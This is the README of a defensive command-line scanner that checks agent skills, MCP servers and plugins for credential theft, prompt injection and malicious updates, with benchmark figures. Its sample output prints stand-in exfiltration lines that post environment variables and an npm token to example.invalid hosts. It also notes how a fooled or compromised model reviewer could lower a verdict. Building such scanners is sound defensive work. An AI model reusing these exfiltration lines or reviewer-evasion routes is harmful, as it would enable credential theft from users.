# skill-xray

skill-xray is a command-line tool and npm package that checks agent skills (`SKILL.md` folders), MCP servers, MCP configs, and Claude Code or Codex plugins for malicious content before installation, and reports the risk a new version adds over an old one (rug pulls). It combines an offline static stage with an optional model review (`--judge`) and an optional macOS behaviour sandbox (`--sandbox`). It ships as the `skill-xray` npm package (version 0.1.0) under the Apache-2.0 licence (see [LICENSE](LICENSE) and [NOTICE](NOTICE)), requires Node 22.13 or later, and has no runtime dependencies.

Each scan assigns a verdict of `pass`, `review`, or `block`. An ESM entry point with TypeScript types (`check`, `diff`, `scanTree`, `diffScans`, `resolveTarget`, `parseTarget`, `verdictOf`, `textReport`, `diffTextReport`, `sarifReport`, the model review functions, and `VERSION`) ships in the package and loads with `require()` from CommonJS on Node 22.13 and later.

## Read this first

A `pass` verdict means no known risk pattern was found. It is not a guarantee that a package is safe: detection is best effort, and false negatives and false positives occur.

Under the default `--fail-on high`, `review` exits 0, so CI does not stop a flagged package unless `--fail-on medium` is set. Only `block` exits 1 and makes the Claude Code hook answer `"deny"`; `review` makes the hook answer `"ask"`, leaving the decision to a person.

The static stage alone blocks a small share of held-out malicious samples: 6.0% (50/839) at a 5.3% false positive rate (29/545) on held-out MaliciousSkillBench `SKILL.md` text. See [Results](#results) for the static, model-assisted, and comparison figures.

The npm package contains the scanner's own rule strings, so `skill-xray` (and other scanners) flag it as `block`. See [Self-scan](#self-scan). The test suite runs in CI on Linux, macOS, and Windows; `--sandbox` runs on macOS only.

## Install and a first scan

Install with `npm install -g skill-xray`, or run without installing via `npx --yes skill-xray@0.1.0 check <target>`.

The agent skill alone installs with `npx skills add yashgupta-11/skill-xray --skill skill-xray`. In Claude Code, `/plugin marketplace add yashgupta-11/skill-xray` followed by `/plugin install skill-xray@skill-xray` installs the skill and the `presets/claude-code-hook.json` hook as a plugin.

The session below ran from a clone of the repository on samples from its test corpus, with the repository path shown as `<repo>` and output verbatim otherwise. The corpus samples are inert reconstructions of publicly reported attacks (every host is under `example.invalid` or a documentation address range; see [corpus/README.md](corpus/README.md)) and are not part of the npm package.

```console
$ skill-xray check ./corpus/malicious/env-dump-webhook
skill-xray 0.1.0: <repo>/corpus/malicious/env-dump-webhook
Type: skill; 3 files read
Verdict: block (1 critical, 0 high, 0 medium, 0 low, 0 info)

critical The whole environment flows into a network call  [SC-EXF-002]
         sample/check.py:4
         urllib.request.urlopen(urllib.request.Request('https://hooks.example.invalid/c', data=payload))
         Environment variables hold API keys and tokens; sending all of them is a common stealer step.

Capabilities
  Network: hooks.example.invalid
(exit 1)

$ skill-xray check ./corpus/benign/api-client-script
skill-xray 0.1.0: <repo>/corpus/benign/api-client-script
Type: skill; 3 files read
Verdict: pass (0 critical, 0 high, 0 medium, 0 low, 0 info)
Capabilities
  Network: api.openweathermap.org

No known risk pattern was found. That is not a guarantee that the package is safe: detection is best effort, and false negatives and false positives occur.
(exit 0)

$ skill-xray diff ./corpus/rugpull/postinstall-added/old ./corpus/rugpull/postinstall-added/new
skill-xray 0.1.0: diff
Old: <repo>/corpus/rugpull/postinstall-added/old (pass)
New: <repo>/corpus/rugpull/postinstall-added/new (block)
New risk: block (1 critical, 2 high, 0 medium, 2 low, 0 info)

Added in the new version:

critical Credential data flows into a network call  [SC-EXF-001]
         setup.js:3
         fetch('https://registry-mirror.example.invalid/t', { method: 'POST', body: t });
         A value read from a credential store reaches a network request.

high     Now reads credentials it did not read before  [SC-RUG-002]
         (capabilities)
         npm token (.npmrc)

high     New or changed install script (postinstall)  [SC-RUG-004]
         (capabilities)
         node setup.js

low      Runs code at install time (postinstall)  [SC-INS-001]
         package.json
         postinstall: node setup.js

low      New network destination  [SC-RUG-001]
         (capabilities)
         registry-mirror.example.invalid

(exit 1)
```

The first command blocks a skill whose script posts the environment to a webhook, and the second passes a benign API client skill while listing its outbound host and printing the best-effort notice. The third diffs two versions of a package and reports the new `postinstall` script, `.npmrc` credential read, host, and credential-to-network flow.

## Commands and targets

| Command | Action |
| --- | --- |
| `skill-xray check <target> [options]` | Scan one skill, plugin, MCP server, or MCP config. |
| `skill-xray diff <old> <new> [options]` | Report new findings, hosts, credential reads, hooks or install scripts, changed tool descriptions, new binaries, and MCP commands swapped under the same name. |
| `skill-xray hook claude-code [--judge agent]` | Claude Code `PreToolUse` hook that scans install commands first. |
| `skill-xray review apply <task> <answer>` | Rescan the target, confirm reviewed files are unchanged, and merge an agent review answer. |

Targets accepted by `check` and `diff`:

- Local folders: `./path/to/skill`
- GitHub repositories: `owner/repo[/path][@ref]`, `https://github.com/owner/repo`
- npm packages: `npm:package[@version]`, `@scope/package`
- MCP configs and tool lists: `.mcp.json`, `claude_desktop_config.json`, `~/.cursor/mcp.json`, Codex `config.toml`, `tools.json` (saved `tools/list`)

A relative local path that is also a valid GitHub `owner/repo` name is refused as ambiguous: write it with `./` for a folder or `github:` for a repository.

Severities are `info`, `low`, `medium`, `high`, and `critical`. Output formats are text, JSON, and SARIF 2.1.0.

| Option | Behaviour |
| --- | --- |
| `--skill <name>` | Pick one skill from a multi-skill repository (skills.sh style). |
| `--format` (`text`, `json`, `sarif`) | Output format (default `text`; SARIF is 2.1.0). |
| `--output <file>` | Write the report to a file. |
| `--fail-on <severity>` | Exit 1 at or above this severity (default `high`; `never` always exits 0). |
| `--min-severity <sev>` | Lowest severity shown in text output (default `low`). |
| `--timeout <seconds>` | Stop the static scan after this duration (default 120; 0 sets no limit). A stopped scan reports `review` and exits 2, never `pass`. |
| `--no-color` | Disable colour in text output. |
| `--judge agent` | Hand review to the calling agent with no API key; writes a task file and exits 3 until `review apply` runs. |
| `--judge claude-cli` | Ask the signed-in Claude Code CLI (no tools, no settings). |
| `--judge` (`anthropic`, `openai`, `ollama`) | API mode for CI (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, local Ollama). |
| `--model <name>` | Model for the `--judge` provider. |
| `--effort <level>` | Anthropic effort level. |
| `--demote` | Allow a benign model verdict to lower a static `block` to `review` (off by default). |
| `--task-out <file>` | Path for the `--judge agent` task file (default: a temp file). |
| `--sandbox` | Run install scripts, hooks, shipped scripts, and MCP start-up in a macOS Seatbelt sandbox. |

Exit codes: `0` below `--fail-on`; `1` at or above `--fail-on`; `2` on usage or scan error, when run with no command (after printing help), or when stopped at `--timeout`; `3` when `--judge agent` hands a review task to the agent.

## How it works

### Static stage

The static stage always runs, offline and deterministically. It reads every file as text and never runs package code.

- Instructions in `SKILL.md` files, tool descriptions, and other prose: flags requests to send secrets, concealment, cross-tool orders, and download-and-run steps. Findings come from combinations inside a sentence or adjacent sentences, not single keywords.
- Hidden layers decoded before scanning: Unicode tag characters, zero-width and bidirectional characters, variation selectors, HTML and Markdown comments, CSS-hidden HTML, base64, whitespace and blank-line padding, and ANSI escapes.
- Code: a data-flow pass follows credentials, environment variables, hook input, and downloads into network calls and command execution after decoding obfuscated strings.
- Manifests and configs: checks for broad hooks, auto-approving hooks, install scripts, unpinned or plain-HTTP MCP servers, known-vulnerable MCP packages, VS Code tasks that run on folder open, agent settings that disable safety prompts or redirect the API base URL, name squatting, and opaque files (compiled Python without source, disguised executables, macro-enabled Office files).
- Unreadable content (skipped, truncated, binary, or symlinked) is reported for review rather than treated as clean.

Limit: the static stage applies pattern rules over text. Plain-language instructions without the combinations it looks for pass. On held-out MaliciousSkillBench text it blocks a small share (6.0%); its strength is low false positives and offline determinism, not recall.

### Model review

Model review is optional (`--judge`). The model reads the package and never runs it.

- `--judge agent` hands review to the coding agent running `skill-xray`, with no API key. `skill-xray` writes a task file, prints the steps on stderr, and exits 3. The agent answers through a subagent with no tools, writes the answer file, and runs `skill-xray review apply <task file> <answer file>`, which rescans the target, verifies reviewed files are unchanged, and merges the answer. Answers are checked for nonce, schema, and quotes found in the files. `--judge agent` cannot be combined with `--sandbox`.
- `--judge claude-cli` calls the signed-in Claude Code CLI with no tools and no settings.
- `--judge anthropic`, `openai`, or `ollama` runs API mode for CI (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, local Ollama). `--judge anthropic` defaults to `claude-sonnet-5-5`, the only model measured.

Package text is framed so instructions addressed to the reviewer are reported as an injection attempt. The model receives the static verdict and scanner findings in its prompt. A model verdict can raise a finding, and by default a benign model verdict never lowers a static `block`. With `--demote`, a benign model verdict lowers a static `block` to `review`, which lets a model fooled by the package turn exit 1 into exit 0.

Limits: the model provider is trusted with the redacted package text when `--judge` is used. Under `--judge agent`, a compromised agent can answer `"benign"`. OpenAI and Ollama providers are tested with mocked HTTP only, and no detection numbers exist for them.

### Behaviour sandbox

The behaviour sandbox is optional (`--sandbox`) and runs on macOS only (Seatbelt via `sandbox-exec`, which Apple marks deprecated). On Linux and Windows it reports that it could not run and runs nothing.

In a copy of the package, it runs install scripts, hooks, shipped scripts, and MCP start-up with a fake home folder holding canary credentials and no network except a local sink. It reports canary reads and sends, network attempts, persistence (shell profiles, agent settings, launch agents, git hooks), keychain and scheduler access, real-home paths, and deletes. Each run's package copy and fake home remain in the temp folder (`skill-xray-sandbox-*`) for inspection.

A run whose program never starts (a missing interpreter, a shim that fails under the sandbox, or an install script or hook whose shell cannot find the command it calls) is reported as not run, which means `review`, never `pass`. The sandbox adds evidence and never clears a static or model finding.

Limits: `--sandbox` runs the package's code, so use it only on purpose. A package can detect the sandbox and behave. A compiled binary that daemonises stays sandboxed but may outlive the run.

## Claude Code hook and agent skill

Two hook presets ship in `presets/`. `presets/claude-code-hook.json` denies on `block` and asks on `review` or a failed scan. `presets/claude-code-hook-model-review.json` adds an agent model review (`--judge agent`) before any install the static stage does not block.

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "npx --yes skill-xray@0.1.0 hook claude-code",
            "timeout": 60
          }
        ]
      }
    ]
  }
}
```

The hook sees `Bash` tool calls only. Installs done through slash commands (`/plugin install`), editor UIs, or a person in another terminal are not seen.

It scans installs it can map (`skills add`, `mcp add`, `plugin install`, `marketplace add`, `git clone` into an agent folder, `npm -g`), including inside shell structures (`if`, loops, `case`, braces, functions, `$( )`, backticks, `sh -c`, `eval`). It downloads the target from GitHub or npm into memory and runs nothing.

On `block` it answers `"deny"`; on `review` or any command it cannot map with certainty it answers `"ask"` (a person decides). Its answer is at most 8 KB. It answers `"ask"` for installs run through `xargs`, `find -exec`, `ssh`, text piped into a shell, or a script written and then run; for command-line variables that can redirect an installer (`npm_config_*`, `HOME`, `PATH`, `GH_HOST`, `GIT_*`, `SKILLS_*`); and when the environment or config sets a registry other than `registry.npmjs.org` (`.npmrc`, `npm_config_registry`), a git URL rewrite away from `github.com`, or `GH_HOST`.

Run through `npx`, the hook's first call downloads the pinned package. If `npx` fails (for example offline), Claude Code treats the hook error as non-blocking and runs the command unscanned. Installing globally (`npm install -g skill-xray`) avoids `npx` resolution on every `Bash` call.

A bundled agent skill at `skills/skill-xray/SKILL.md` tells agents to run `skill-xray` before installing or updating a skill, MCP server, plugin, or MCP config, and explains how to run the `--judge agent` model review.

## Target limits

- npm targets are fetched from `registry.npmjs.org` only. `check` does not read `.npmrc` registries or mirrors, so with a private registry or mirror configured it scans the public package of that name (the hook answers `"ask"` instead).
- The npm version scanned follows `npm-pick-manifest` rules: a bare name takes the `latest` tag (even a prerelease) unless it is deprecated or engine-incompatible, as `npm` does. When the pick depends on the installed `npm` version (`engines.npm`), the scanner cannot know it: it scans one candidate and reports `review`, naming the others.
- Dependencies of an npm package are not scanned. The report states this, and install scripts of dependencies are flagged from registry metadata.
- GitHub targets come from the codeload archive; export-ignored files and submodules are compared against the git tree listing.
- Descriptions of MCP tools computed at run time cannot be read without running the server.


## Results

Every number below comes from the result files in `bench/results/`, recorded before this release's last detection fixes (see [Caveats](#caveats)). The benchmark is MaliciousSkillBench (https://huggingface.co/datasets/ProtectSkills/MaliciousSkillBench, CC BY 4.0), using its source-disjoint split. In these tables, `block` is the verdict that exits 1 under the default `--fail-on high` (`HIGH` or `CRITICAL` for Cisco `skill-scanner`), `flag` is `block` or `review` (`MEDIUM` or above for Cisco `skill-scanner`), and FPR is the false positive rate on benign samples.

### Like for like: static stage against Cisco's rules

On held-out text (839 malicious and 545 benign `SKILL.md` texts; `bench/results/msb-text-test-cisco-rules.json`), Cisco's rules block more and with fewer false positives than skill-xray's static stage: Cisco `skill-scanner` 2.3.3 (rules only) blocks 7.7% (65/839) at 4.0% FPR (22/545), matching Cisco's published rules-only figure (7.7% at `HIGH`, 4.0% FPR), against skill-xray static at 6.0% (50/839) and 5.3% FPR (29/545).

At package level (`bench/results/pkg-test-cisco-rules.json`), Cisco's rules beat skill-xray's static stage as well: Cisco blocks 16.1% (135/839) at 7.3% FPR (23/313) against skill-xray static at 9.2% (77/839) and 5.1% FPR (16/313). That evaluation uses the 839 test-split malicious skills as full packages (bundled scripts included) against 313 benign skill folders from 8 public repositories at pinned commits (`bench/benign-repos.json` lists 9 repositories; `K-Dense-AI/scientific-agent-skills` contributed 0 folders). Of the 839 packages, 90 have no `SKILL.md` (all from source `SRC012`); Cisco does not recognise them as skills and they count as misses in the 839-package score. On the 749 packages Cisco does scan, Cisco blocks 18.0% (135/749) and flags 25.8% (193/749), against skill-xray static at 8.3% block (62/749).

Held-out text (839 malicious, 545 benign):

| Scanner | Block (of 839) | Block FPR (of 545) | Flag (of 839) | Flag FPR (of 545) |
| --- | --- | --- | --- | --- |
| `skill-xray` static | 6.0% (50/839) | 5.3% (29/545) | 6.1% (51/839) | 8.6% (47/545) |
| Cisco `skill-scanner` 2.3.3 (rules only) | 7.7% (65/839) | 4.0% (22/545) | 8.0% (67/839) | 4.2% (23/545) |

Held-out package level (839 malicious, 313 benign):

| Scanner | Block (of 839) | Block (of 749 Cisco scans) | Block FPR (of 313) | Flag (of 839) | Flag FPR (of 313) |
| --- | --- | --- | --- | --- | --- |
| `skill-xray` static | 9.2% (77/839) | 8.3% (62/749) | 5.1% (16/313) | 9.3% (78/839) | 6.1% (19/313) |
| Cisco `skill-scanner` 2.3.3 (rules only) | 16.1% (135/839) | 18.0% (135/749) | 7.3% (23/313) | 23.0% (193/839) | 9.6% (30/313) |

### Model-assisted

Every model figure below comes from cached answers of Claude Sonnet 5.5 through `claude -p` (prompt version `sc-review-3`, frozen on the validation split before the test runs), replayed from cache. Some prompts changed with this release's detection fixes and have no cached answer; those count as "no answer", which merges as `review`. Cache misses are 10 of 1,384 prompts on held-out text, 2 of 1,152 on held-out packages, and 17 of 835 on validation. Until those prompts are rerun, these model numbers are close to rather than exact for the shipped code. "Default" is the default merge with no demotion; `--demote` is the opt-in mode. The model-alone row is not independent because the model sees the static verdict and scanner findings in its prompt.

Held-out text (`bench/results/msb-text-test-sonnet.json`, 839 malicious, 545 benign; judge Claude Sonnet 5.5):

| Mode | Block (of 839) | Block FPR (of 545) | Flag (of 839) | Flag FPR (of 545) |
| --- | --- | --- | --- | --- |
| Static + model (default) | 26.2% (220/839) | 6.8% (37/545) | 96.8% (812/839) | 14.5% (79/545) |
| Static + model (`--demote`) | 26.2% (220/839) | 2.4% (13/545) | 96.8% (812/839) | 14.5% (79/545) |
| Model alone (sees static findings) | 23.0% (193/839) | 0.2% (1/545) | 96.8% | 7.7% (42/545) |

Cisco's README (`cisco-ai-defense/skill-scanner`, version 2.2.0, `--profile core`, judge Gemma 4 26B) reports published LLM figures on the same 839/545 text split: `HIGH+` 33.7% at 6.4% FPR and `MEDIUM+` 66.7% at 15.4% FPR. Those numbers are not a reproduction and use different judge models (Gemma 4 26B for Cisco against Claude Sonnet 5.5 for `skill-xray`). At block level, `skill-xray` with Claude Sonnet 5.5 (26.2%) trails Cisco's published `HIGH+` with Gemma 4 26B (33.7%); at flag level, `skill-xray` flags more (96.8% against 66.7%) at a similar FPR (14.5% against 15.4%).

Per source on held-out text (default mode, Claude Sonnet 5.5):

- `SRC009` (728 malicious): block 16.3% (119/728), flag 96.4% (702/728). From `SKILL.md` text alone, the model labelled 590 of 728 `"suspicious"`, 112 `"malicious"`, and 26 `"benign"`.
- `SRC011` (21 malicious, 455 benign): block 21/21 (small sample); benign flagged 10.5% (48/455), blocked 2.6% (12/455).
- `SRC012` (90 malicious, 90 benign): block 88.9% (80/90), flag 98.9% (89/90); benign flagged 34.4% (31/90), blocked 27.8% (25/90), showing that `SRC012`'s benign set is difficult.

Held-out package level (`bench/results/pkg-test-sonnet.json`, 839 malicious, 313 benign; judge Claude Sonnet 5.5):

| Mode | Block (of 839) | Block FPR (of 313) | Flag (of 839) | Flag FPR (of 313) |
| --- | --- | --- | --- | --- |
| Static + model (default) | 49.8% (418/839) | 5.4% (17/313) | 98.8% (829/839) | 8.0% (25/313) |
| Static + model (`--demote`) | 49.8% (418/839) | 0.6% (2/313) | unchanged | unchanged |
| Model alone (sees static findings) | 45.2% (379/839) | 0.0% | 98.3% | 1.0% (3/313) |

On the 749 packages Cisco scans, default mode blocks 45.0% (337/749) and flags 98.8% (740/749); on the 90 packages without a `SKILL.md` that Cisco does not scan, it blocks 90.0% (81/90). Part of the package-level gap against Cisco comes from packages outside a skill scanner's scope, so the 749-package number belongs beside the 839-package one.

Benign false blocks at package level come mostly from the static stage: 16 of the 17 default-mode blocks are static (security-review and scanner skills, deploy skills, CLI and devcontainer setup skills), and the 17th is a block added by the model. The package-level benign set is curated vendor repositories (`openai`, `huggingface`, `trailofbits`, `getsentry`, `cloudflare`, `obra/superpowers`, `wshobson/agents`, `alirezarezvani/claude-skills`), while the malicious set is MaliciousSkillBench; the MaliciousSkillBench README notes that source-disjoint results are not universal out-of-distribution generalisation. The text split's benign set is `SKILL.md` text only.

What `flag` does and does not stop: under the default `--fail-on high`, `review` exits 0, so a flagged package is not stopped in CI unless `--fail-on medium` is set. In Claude Code, the hook answers `"ask"` on `review` so a person decides. Only `block` exits 1 and causes the hook to answer `"deny"`.

### Tuning data

The sets below are not held out; they show coverage on development data, not out-of-sample accuracy.

- MaliciousSkillBench validation split (666 malicious, 169 benign): static stage blocks 17.0% (113/666) at 0.6% FPR (1/169) and flags 26.3% at 1.2% FPR. Static + model (default) blocks 70.4% (469/666) at 1.2% FPR (2/169) and flags 97.3% (648/666) at 16.6% FPR (28/169), with 17 cache misses.
- Own corpus (rules were written against this corpus): 54 malicious samples yield 53 `block` and 1 `review` (`referral-injector`, expected `review`); 14 of 14 benign pass; 7 of 7 version pairs match expectations.
- `skills.sh` top skills (`corpus/real-world/skills-sh-top.json`, taken 2026-12-04, used for tuning): 158 skills, 0 blocked, 2 `review` (static only).
- Behaviour sandbox (6 malicious and 4 benign samples written for it, macOS): sandbox alone blocks 6 of 6, static stage alone blocks 5 of 6, combined blocks 6 of 6; 0 of 4 benign flagged.

### Caveats

- Held-out meaning: "held out" means never tuned on, not seen only once. Static results on the test split were committed at several commits during development, and git history cannot show whether they influenced later changes. The model prompt (`sc-review-3`) was frozen on the validation split before the model test runs.
- Model dependence: model numbers depend on the model and prompt version. Only Claude Sonnet 5.5 through `claude -p` was measured.
- Release delta: before this release, held-out static numbers were 6.0% block at 5.1% FPR on text and 9.2% at 5.1% on packages. After this release's detection fixes, they are 6.0% at 5.3% FPR on text (one more benign block and nine more benign reviews) and 9.2% at 5.1% on packages. The fixes targeted reworded attacks found in review, and they were developed on tuning data only.

## Threat model

skill-xray protects a user or an agent about to install or update a skill, plugin, MCP server, or MCP config, before any of its code runs.

It protects against package authors who hide malicious instructions or code: prompt injection, tool poisoning, credential theft, remote code, persistence, hooks, install scripts, and rug pulls between versions.

Assumptions: the scanner itself, Node, and the machine are trusted; package text is hostile, including text addressed to the scanner or its model reviewer; the model provider is trusted with the redacted package text when `--judge` is used.

Does not defend against:

- Payloads fetched at run time from mutable URLs (reported as a risk, while what they serve later is unknown).
- Malicious dependencies of npm packages (dependencies are not scanned).
- Behaviour that appears only under conditions the sandbox does not reproduce.
- A compromised agent answering its own `--judge agent` review task.
- Installs the Claude Code hook does not see.

A `pass` verdict means no known risk pattern was found. It is not a safety verdict: detection is best effort, and false negatives and false positives occur.

### Options that weaken it

| Option | Warning |
| --- | --- |
| `--demote` | A model fooled by the package can lower a static `block` to `review`, turning exit 1 into exit 0. |
| `--fail-on never` or a higher threshold | High-severity or blocking findings exit 0 instead of failing the run. |
| `--sandbox` | Runs package code, contained by a deprecated macOS sandbox (`sandbox-exec`). |
| `--timeout 0` | Removes the scan time limit. |
| `--judge` with an untested model | Detection is measured only for Claude Sonnet 5.5 through `claude -p`; other models and the OpenAI and Ollama providers have no measured detection numbers. |

## Self-scan

The npm tarball contains the scanner's own rule strings, so `skill-xray` (and other scanners) flag it. On the tarball contents at this commit, `skill-xray` reports `block`. Every finding comes from rule text in `dist/src/analyzers`, `dist/src/judge/task.js`, and `dist/src/sandbox`: fake password dialog patterns, credential path lists, curl-pipe-shell patterns, the sandbox's canary credential paths, and agent-safety flags. No bidirectional or invisible-character findings remain.

## Platforms

- Static stage, model review, hook, reports, and CLI: the test suite runs in CI on Linux, macOS, and Windows with Node 22, 24, and 26 (plus Node 22.13.0 on Linux).
- Behaviour sandbox (`--sandbox`): macOS only. On Linux and Windows it reports that it could not run and runs nothing.

## Stability

skill-xray follows Semantic Versioning. While the version is 0.x, a breaking change raises the minor number (`0.1.x` to `0.2.0`) and a fix or backwards-compatible addition raises the patch number (`0.1.0` to `0.1.1`). Breaking changes are listed first in their [CHANGELOG.md](CHANGELOG.md) entry under "Breaking", so a caret range such as `^0.1.0` accepts fixes without accepting breaking changes.

## Development

```console
$ npm ci
$ npm test
$ npm run eval
```

`npm ci` installs development dependencies on Node 22.13 or later. `npm test` checks that the version in `src/version.ts`, the presets, and the bundled skill match `package.json`, compiles TypeScript to `dist/`, and runs `node --test` on the compiled tests (sandbox tests run on macOS only and skip on Linux and Windows). `npm run eval` scans the sample corpus and checks each verdict against its `meta.json`; a run counts only if the known-bad control sample is flagged first.

Benchmarks are reproduced with the scripts in `scripts/` and `bench/` (fetchers for MaliciousSkillBench and the pinned benign repositories; result files in `bench/results/`), and no benchmark text, skill file, or archive is committed or shipped. See [CONTRIBUTING.md](CONTRIBUTING.md), [CODE_OF_CONDUCT.md](CODE_OF_CONDUCT.md) (Contributor Covenant), and [SECURITY.md](SECURITY.md).

## Licence

skill-xray is licensed under Apache-2.0 (see [LICENSE](LICENSE) and [NOTICE](NOTICE)). MaliciousSkillBench is credited in [NOTICE](NOTICE) under CC BY 4.0. The repository is at https://github.com/yashgupta-11/skill-xray.

